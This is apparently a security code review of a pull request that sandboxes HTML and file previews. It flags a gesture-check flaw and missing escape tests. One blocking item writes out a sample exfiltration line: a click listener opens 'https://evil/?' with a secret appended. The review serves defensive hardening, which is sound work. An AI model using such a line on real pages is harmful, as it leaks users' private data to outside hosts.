# QF-C1 review 1 (PR #1770): verdict CHANGES

## Blocking
1. content-01/sec-1-02 exfil path stays open by one click. takeGesture (popups.ts) only asks "was there any trusted click/key in this guest in the last few seconds"; it is not tied to the link or URL. A Library page can run `addEventListener('pointerdown', () => window.open('https://evil/?'+secret))` (or `location=`), and the person's first click anywhere on the page opens a Browser tab with the data in the URL. Decision text says navigation and new windows to outside go through the existing ask-before-open path; the PR opens the tab with no prompt. Fix: for a file page (no net switch), show an ask-before-open confirm with the full URL, or only accept a navigation whose URL equals the href of the anchor the trusted click landed on (record it in popupGesture preload) and drop script-initiated window.open.
2. Missing automated test for the escape case. Required: "test that a page cannot fetch a sibling and send it out by any request type". Only a live probe in audit-1219 (not in the repo) and string-pin tests of pageCsp exist. Nothing tests allowsNet default-deny, the session filter, the net page serving only the entry (404 for siblings), or the hash/edit invalidation in body(). Fix: extract those decisions into pure functions (or add an e2e/pr spec using the probe page) and test them; a test that fails without the filter.

## Minor
- Quick Look test "pdf and docx first page via Quick Look" fails here (xlsx returned svg); file not touched by the PR, likely environment; confirm on origin/build.
- Previously cached Quick Look PNGs for HTML files (keyed id+version) are still served.
- Views already stored over 2 MB are kept; cap applies to new views only.
- Net pages share one partition, so cookies set by one allowed page are visible to another.
- Snippet map can hold 100 x 2 MB in main.
- cleanCss leaves `src(...)`/`paint()`/`element()` untouched (pre-existing, not escapable beyond that).

## Checked, holds
- cleanCss: 31 spellings (escapes, comments, double escapes, 6-digit, uppercase, image-set, @import, cursor, namespace) all stripped.
- jsonForScript used at all script embeds found (pageDialogs, tsxShell, sandboxRender, pdf); escapes < > & U+2028/9.
- viewOf throws are caught by postApp and onResult (logged, text result kept).
- CSP default-deny + session filter (unknown guest = cancel) covers workers; net page is entry-only and re-checks bytes as served.
- content-03 decision (live html fences intended, sandbox without same-origin, no network) is sound; content-04, content-05, content-10 fine.
- Existing tests: htmlCsp, officeSandbox, viewerHeader, htmlScope (28 pass), server thumb/genui/mcp-apps/pdf pass except the QL item, protocol scriptjson passes.
- Worktree clean; probe file deleted.
